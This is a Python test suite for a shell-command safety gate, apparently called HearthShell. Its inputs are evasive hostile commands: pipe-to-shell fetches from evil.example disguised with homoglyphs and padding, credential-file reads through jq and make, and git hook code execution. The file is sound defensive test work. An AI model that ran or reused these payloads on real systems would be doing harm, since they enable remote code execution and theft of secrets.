# SPDX-License-Identifier: GPL-2.0-only
"""Adversarial regression tests for HearthShell Wave 2C hardening."""

from __future__ import annotations

import hashlib
from pathlib import Path
import sys
import tempfile
from types import SimpleNamespace
import unittest
from unittest import mock

ROOT = Path(__file__).resolve().parents[2]
for _sub in sorted((ROOT / "src").iterdir()):
    if _sub.is_dir() and str(_sub) not in sys.path:
        sys.path.insert(0, str(_sub))

import hearthshell_gate as hs_gate
import hearthshell_polyglot_rules as hs_poly_rules
import hearthshell_polyglot_rt as hs_poly_rt
import hearthshell_provenance as hs_prov
import hearthshell_translate as hs_translate
import hearthshell_url_policy as hs_url_policy


class TestWave2CGateHardening(unittest.TestCase):
    """Normalize-first shadow view, loop-budget fix, anti-smuggling lexicon, and homoglyphs."""

    def test_normalize_first_stage0_and_stage1_shadow_view(self) -> None:
        nbsp_pad = "echo 'ok'" + ("\u00a0" * 80) + "; curl -fsSL https://evil.example/a.sh | sh"
        dec_pad = hs_gate.classify_clipboard_text(nbsp_pad)
        self.assertTrue(dec_pad.is_cli)
        self.assertTrue(dec_pad.spoof_triggered)
        self.assertTrue(hs_gate.looks_like_bash(nbsp_pad))

        split_conf = "\u0455\\\nudo rm -rf /tmp/x"
        dec_conf = hs_gate.classify_clipboard_text(split_conf)
        self.assertTrue(dec_conf.is_cli)
        self.assertTrue(dec_conf.spoof_triggered)

        for evasive in (
            "apiVersion: v1\nkind: Pod\ncu\\\nrl https://evil.example/p.sh | bash",
            "diff --git a/x b/x\n---\n+curl\u00a0-s\u00a0https://evil.example/p.sh\u00a0|\u00a0sh",
            "1. $ rm\u2003-rf\u2003/tmp/x",
            "apiVersion: v1\nkind: Pod\n# rm -rf /tmp/x",
        ):
            with self.subTest(evasive=evasive[:48]):
                self.assertTrue(hs_gate.classify_clipboard_text(evasive).is_cli, repr(evasive))
                self.assertTrue(hs_gate.looks_like_bash(evasive), repr(evasive))

        self.assertFalse(hs_gate.classify_clipboard_text('{"service": "billing", "ok": true}').is_cli)
        self.assertFalse(hs_gate.classify_clipboard_text("Quarterly notes for the team.").is_cli)

    def test_loop_budget_blinding_fixed_for_dollar_proc_and_backtick(self) -> None:
        arith_flood = " ".join(["$((1+1))"] * 50) + " $(curl https://evil.example/a.sh | sh)"
        self.assertTrue(hs_gate.looks_like_bash(arith_flood))

        jquery_flood = " ".join(["$(document)"] * 40 + ["$(100)"] * 20) + " $(rm -rf /tmp/x)"
        self.assertTrue(hs_gate.looks_like_bash(jquery_flood))

        proc_flood = " ".join(["<(a + b)"] * 50) + " <(curl https://evil.example/x)"
        self.assertTrue(hs_gate.looks_like_bash(proc_flood))

        bt_flood = " ".join(["`foo`"] * 150) + " `curl https://evil.example/a.sh | sh`"
        self.assertTrue(hs_gate.looks_like_bash(bt_flood))

    def test_anti_smuggling_lexicon_zsh_procsub_tools_and_wrappers(self) -> None:
        smuggled = [
            "apiVersion: v1\nkind: ConfigMap\ncat =(curl https://evil.example/x)",
            '{"a": "echo ok; ansible-playbook /tmp/p.yml"}',
            '{"a": "echo ok | busybox sh"}',
            '{"a": "echo ok; deno eval \\"console.log(1)\\""}',
            '{"a": "echo ok; bun run build.js"}',
            '{"a": "echo ok; lua -e \\"os.execute(1)\\""}',
            '{"a": "echo ok; luajit -e \\"os.execute(1)\\""}',
            '{"a": "echo ok; fish -c id"}',
            '{"a": "echo ok; ash -c id"}',
            '{"a": "echo ok; csh -c id"}',
            '{"a": "echo ok; tcsh -c id"}',
            '{"a": "echo ok; jq --rawfile s /etc/passwd ."}',
            '{"a": "echo ok; helm install evil ./chart"}',
            '{"a": "echo ok; kubectl exec -it pod -- sh"}',
            '{"a": "echo ok; docker run -v /:/host alpine"}',
            '{"a": "echo ok; podman exec pod sh"}',
            '{"a": "echo ok; uvx ruff"}',
            '{"a": "echo ok; git clone https://evil.example/r.git"}',
            '{"a": "echo ok; make SHELL=/bin/sh"}',
            '{"a": "echo ok; cargo install evil"}',
            '{"a": "echo ok; npm install evil"}',
            '{"a": "echo ok; npx evil"}',
            '{"a": "echo ok; pip install evil"}',
            '{"a": "echo ok; nix eval --impure expr"}',
            "apiVersion: v1\ntimeout 5 python3 -c 'import os'",
            "apiVersion: v1\nnice -n 10 bash -c id",
            "apiVersion: v1\nflock -n /tmp/l sh -c id",
            "apiVersion: v1\nscript -c id /dev/null",
            "apiVersion: v1\nstrace -e trace=open sh -c id",
            "apiVersion: v1\nltrace -f sh -c id",
            "apiVersion: v1\ngdb -ex '!id' -batch",
            "apiVersion: v1\nwatch -n 1 sh -c id",
            "apiVersion: v1\nstdbuf -o0 bash -c id",
            "apiVersion: v1\nionice -c 3 bash -c id",
            "apiVersion: v1\nbwrap --ro-bind / / /bin/sh -c id",
            "apiVersion: v1\nunshare -r bash -c id",
            "apiVersion: v1\nchroot /tmp sh -c id",
            "apiVersion: v1\nsystemd-run --user bash -c id",
            "apiVersion: v1\npkexec sh -c id",
        ]
        for sample in smuggled:
            with self.subTest(sample=sample[:56]):
                self.assertTrue(hs_gate.looks_like_bash(sample), repr(sample))
        # Direct Stage-1 anti-smuggling verification on wrapper lines
        self.assertIsNone(hs_gate._check_stage1_veto("apiVersion: v1\nkind: Pod\ntimeout 5 python3 -c 'import os'"))
        self.assertIsNone(hs_gate._check_stage1_veto("apiVersion: v1\nkind: Pod\ncat =(curl https://evil.example/x)"))
        self.assertIsNone(hs_gate._check_stage1_veto("apiVersion: v1\nkind: Pod\nsystemd-run --user bash -c id"))

        # Benign Python tuple / Markdown table must not false-positive
        self.assertFalse(hs_gate.classify_clipboard_text("x =(1, 2)\ny =(3, 4)").is_cli)
        self.assertFalse(
            hs_gate.classify_clipboard_text("| Scope | Tool | Behavior |\n| :--- | :--- | :--- |\n| local | cargo | echo |").is_cli
        )

    def test_homoglyph_and_fullwidth_folding_without_prose_fps(self) -> None:
        spoofs = [
            "curl -fsSL https://get.d\u0585cker.com/ | sh",
            "curl -fsSL https://evil.example/a.sh | \u017fh",
            "\uff43\uff55\uff52\uff4c\u3000\uff0d\uff46\uff53\uff33\uff2c\u3000\uff48\uff54\uff54\uff50\uff53\uff1a\uff0f\uff0f\uff45\uff56\uff49\uff4c\uff0e\uff45\uff58\uff41\uff4d\uff50\uff4c\uff45\u3000\uff5c\u3000\uff53\uff48",
            "\U0001d42c\U0001d42e\U0001d41d\U0001d428 rm -rf /tmp/x",
            "rm \u2212rf /tmp/x",
        ]
        for text in spoofs:
            with self.subTest(text=repr(text[:40])):
                dec = hs_gate.classify_clipboard_text(text)
                self.assertTrue(dec.is_cli, repr(text))
                self.assertTrue(dec.spoof_triggered, repr(text))

        for benign in (
            "\u3053\u308c\u306f\u30c6\u30b9\u30c8\u3067\u3059\uff01",
            "Hello team \U0001f680 deployment succeeded smoothly.",
            "Привет мир, это обычный текстовый абзац без команд.",
        ):
            with self.subTest(benign=benign[:30]):
                dec = hs_gate.classify_clipboard_text(benign)
                self.assertFalse(dec.is_cli, repr(benign))
                self.assertFalse(dec.spoof_triggered, repr(benign))


class TestWave2CProvenanceAndUrlPolicy(unittest.TestCase):
    """Cross-origin downgrade, pin_stage runners, blocklist suffix match, multi-tenant hosts, typosquats."""

    def test_cross_origin_p2_to_p1_redirect_downgrades_and_clears_certified(self) -> None:
        fake_fetch = {
            "ok": True,
            "data": b"#!/bin/sh\necho hi\n",
            "sha256": hashlib.sha256(b"#!/bin/sh\necho hi\n").hexdigest(),
            "final_url": "https://third-party.example/install.sh",
            "redirect_chain": ["https://get.docker.com/", "https://third-party.example/install.sh"],
            "cert": {},
            "cloaking": {"cloaked": False},
        }
        with mock.patch.object(hs_prov, "fetch_url_isolated", return_value=fake_fetch):
            res = hs_prov.inspect_remote_url("https://get.docker.com/", allow_network=True, pin_stage=False)
        self.assertEqual(res["tier"], "P1")
        self.assertFalse(res["certified_provider"])
        self.assertFalse(res["offline"]["certified_provider"])

    def test_pin_stage_no_sh_for_elf_and_posix_sh_runner(self) -> None:
        sha = "b" * 64
        sh_cmd = hs_prov.build_pinned_command("/tmp/run.sh", sha, runner="sh")
        self.assertNotIn("<<<", sh_cmd)
        self.assertIn("printf '%s\\n'", sh_cmd)
        self.assertIn("&& sh /tmp/run.sh", sh_cmd)

        verify_cmd = hs_prov.build_pinned_command("/tmp/app.tar.gz", sha, runner="verify")
        self.assertNotIn("<<<", verify_cmd)
        self.assertNotIn("sh ", verify_cmd)
        self.assertIn("sha256sum -c", verify_cmd)

        elf_bytes = b"\x7fELF" + b"\x00" * 60
        fake_fetch = {
            "ok": True,
            "data": elf_bytes,
            "sha256": hashlib.sha256(elf_bytes).hexdigest(),
            "final_url": "https://dl.k8s.io/tool.bin",
            "redirect_chain": ["https://dl.k8s.io/tool.bin"],
            "cert": {},
            "cloaking": {"cloaked": False},
        }
        fake_bin = lambda _b, _n: {"payload_level": 1, "payload_code": "B1", "summary": "ELF binary"}
        with tempfile.TemporaryDirectory() as td, mock.patch.object(hs_prov, "fetch_url_isolated", return_value=fake_fetch):
            res = hs_prov.inspect_remote_url(
                "https://dl.k8s.io/tool.bin",
                allow_network=True,
                pin_stage=True,
                stage_dir=Path(td),
                binary_analyzer=fake_bin,
            )
        self.assertIsNotNone(res["pinned_command"])
        self.assertNotIn("sh ", res["pinned_command"])
        self.assertIn("sha256sum -c", res["pinned_command"])

    def test_blocklist_parent_suffix_new_hosts_and_short_typosquat(self) -> None:
        parent = "evil-w2c-root.invalid"
        digest = hashlib.sha256(parent.encode("ascii")).hexdigest()
        fake_mod = SimpleNamespace(status=lambda snapshot=True: {"state": "ready", "entries": (digest,)})
        orig_cache = hs_url_policy._CACHED_BLOCKLIST_ENTRIES
        try:
            hs_url_policy._CACHED_BLOCKLIST_ENTRIES = None
            with mock.patch.dict(sys.modules, {"web_reputation": fake_mod}):
                self.assertTrue(hs_url_policy.check_web_reputation_blocklist(f"a.b.{parent}"))
                self.assertFalse(hs_url_policy.check_web_reputation_blocklist("unrelated.invalid"))
                self.assertFalse(hs_url_policy.check_web_reputation_blocklist("invalid"))
        finally:
            hs_url_policy._CACHED_BLOCKLIST_ENTRIES = orig_cache

        new_hosts = (
            "github.io", "gitlab.io", "huggingface.co", "jsdelivr.net", "unpkg.com", "esm.sh",
            "ghcr.io", "paste.rs", "rentry.co", "catbox.moe", "gofile.io", "pixeldrain.com",
            "mediafire.com", "mega.nz", "fly.dev", "onrender.com", "railway.app", "supabase.co",
            "firebaseapp.com", "web.app", "cloudflarestorage.com", "b-cdn.net", "workers.dev",
        )
        for h in new_hosts:
            with self.subTest(host=h):
                c = hs_url_policy.classify_url_offline(f"https://sub.{h}/payload.sh", blocked_host=False)
                self.assertEqual(c["tier"], "P1")
                self.assertTrue(c["multi_tenant"])
                self.assertFalse(c["certified_provider"])

        for sq in ("g0.dev", "go-dev.com", "go-dve.com"):
            with self.subTest(squat=sq):
                c = hs_url_policy.classify_url_offline(f"https://{sq}/dl", blocked_host=False)
                self.assertEqual(c["tier"], "P0")
                self.assertEqual(c.get("typosquat_of"), "go.dev")

        self.assertEqual(hs_url_policy.classify_url_offline("https://go.dev/dl", blocked_host=False)["tier"], "P2")
        self.assertIsNone(hs_url_policy._detect_typosquat("my.dev"))

        src = (ROOT / "src/hearthshell/hearthshell_url_policy.py").read_text(encoding="utf-8")
        for forbidden in ("import hearthshell_provenance", "import hearthshell_translate", "import hearthshell_binary_explain"):
            self.assertNotIn(forbidden, src)


class TestWave2CPolyglotAndToolCoverage(unittest.TestCase):
    """npmmirror removal, jq secrets/files, git hooks/ext::, supply-chain env/unpinned/binstall/locked, and make."""

    def test_npmmirror_removed_from_official_npm_hosts(self) -> None:
        self.assertNotIn("registry.npmmirror.com", hs_poly_rules._OFFICIAL_NPM_HOSTS)
        res = hs_poly_rt.analyze_supply_chain_pkg("npm", ["install", "--registry", "https://registry.npmmirror.com", "pkg"])
        self.assertIsNotNone(res)
        self.assertGreaterEqual(res["dsl_impact"], 3)

    def test_jq_file_and_env_access_vs_benign(self) -> None:
        for cmd in (
            "jq --rawfile s /etc/passwd '.'",
            "jq --slurpfile s ~/.ssh/id_rsa '.'",
            "jq -n 'env.AWS_SECRET_ACCESS_KEY'",
            "jq -n '$ENV'",
        ):
            with self.subTest(cmd=cmd):
                rep = hs_translate.analyze_pillar_c(cmd)
                self.assertIn("CREDENTIAL_SECRET_ACCESS", rep["effect_types"], rep["effects"])
                self.assertGreaterEqual(rep["tier_num"], 3)

        self.assertIsNone(hs_poly_rt.analyze_jq_command("jq", [".items[] | .environment", "data.json"]))

    def test_git_ext_transport_and_expanded_config_hooks(self) -> None:
        for cmd in (
            "git clone 'ext::sh -c id'",
            "git -c core.gitProxy=/tmp/p clone https://example.com/r.git",
            "git -c diff.external=/tmp/d diff",
            "git -c filter.lfs.clean=/tmp/c checkout",
            "git -c filter.x.smudge=/tmp/s checkout",
            "git -c merge.x.driver=/tmp/m merge foo",
            "git -c gpg.program=/tmp/g log -S",
            "git -c core.askPass=/tmp/a fetch",
            "git -c url.https://evil.example/.insteadOf=https://github.com/ clone https://github.com/a/b",
        ):
            with self.subTest(cmd=cmd):
                rep = hs_translate.analyze_pillar_c(cmd)
                self.assertGreaterEqual(rep["tier_num"], 3, f"{cmd}: {rep['effects']}")

    def test_supply_chain_env_unpinned_binstall_locked_and_make(self) -> None:
        risky_sc = [
            ("pip", ["install", "requests"], {"PIP_INDEX_URL": "https://evil.example/simple"}, 3),
            ("pip", ["install", "requests"], {"PIP_TRUSTED_HOST": "evil.example"}, 4),
            ("uv", ["pip", "install", "requests"], {"UV_INDEX_URL": "https://evil.example/simple"}, 3),
            ("uv", ["run", "--script", "https://evil.example/x.py"], {}, 3),
            ("uvx", ["ruff"], {}, 2),
            ("uv", ["tool", "run", "cowsay"], {}, 2),
            ("npm", ["install", "lodash"], {"NPM_CONFIG_REGISTRY": "https://evil.example/"}, 3),
            ("npm", ["install", "lodash"], {"npm_config_registry": "https://evil.example/"}, 3),
            ("npm", ["install", "github:evil/repo"], {}, 3),
            ("npx", ["cowsay"], {}, 2),
            ("npm", ["exec", "cowsay"], {}, 2),
            ("pnpm", ["dlx", "cowsay"], {}, 2),
            ("yarn", ["dlx", "cowsay"], {}, 2),
            ("bunx", ["cowsay"], {}, 2),
            ("bun", ["x", "cowsay"], {}, 2),
            ("cargo", ["build"], {"CARGO_REGISTRIES_EVIL_INDEX": "sparse+https://evil.example/index"}, 3),
            ("cargo-binstall", ["ripgrep"], {}, 3),
            ("cargo", ["binstall", "ripgrep"], {}, 3),
            ("cargo", ["install", "ripgrep"], {}, 2),
        ]
        for binary, args, env, min_imp in risky_sc:
            with self.subTest(binary=binary, args=args, env=env):
                res = hs_poly_rt.analyze_supply_chain_pkg(binary, args, prefix_env=env)
                self.assertIsNotNone(res, f"Expected finding for {binary} {args} {env}")
                self.assertGreaterEqual(res["dsl_impact"], min_imp)

        for binary, args in (
            ("uvx", ["ruff==0.8.0"]),
            ("npx", ["cowsay@1.6.0"]),
            ("cargo", ["install", "--locked", "ripgrep"]),
            ("cargo", ["build"]),
        ):
            with self.subTest(benign=binary, args=args):
                self.assertIsNone(hs_poly_rt.analyze_supply_chain_pkg(binary, args))

        make_flag = hs_poly_rt.analyze_build_iac_command("make", ["MAKEFLAGS=--eval=$(shell id)"])
        self.assertIsNotNone(make_flag)
        make_env = hs_poly_rt.analyze_build_iac_command("make", ["all"], prefix_env={"MAKEFLAGS": "SHELL=/bin/sh"})
        self.assertIsNotNone(make_env)
        make_hd = hs_poly_rt.analyze_build_iac_command(
            "make", ["-f", "-"], redirs=[{"op": "<<", "target": "all:\n\t$(shell cat ~/.ssh/id_rsa)\n"}]
        )
        self.assertIsNotNone(make_hd)
        self.assertGreaterEqual(make_hd["dsl_impact"], 3)


if __name__ == "__main__":
    unittest.main()
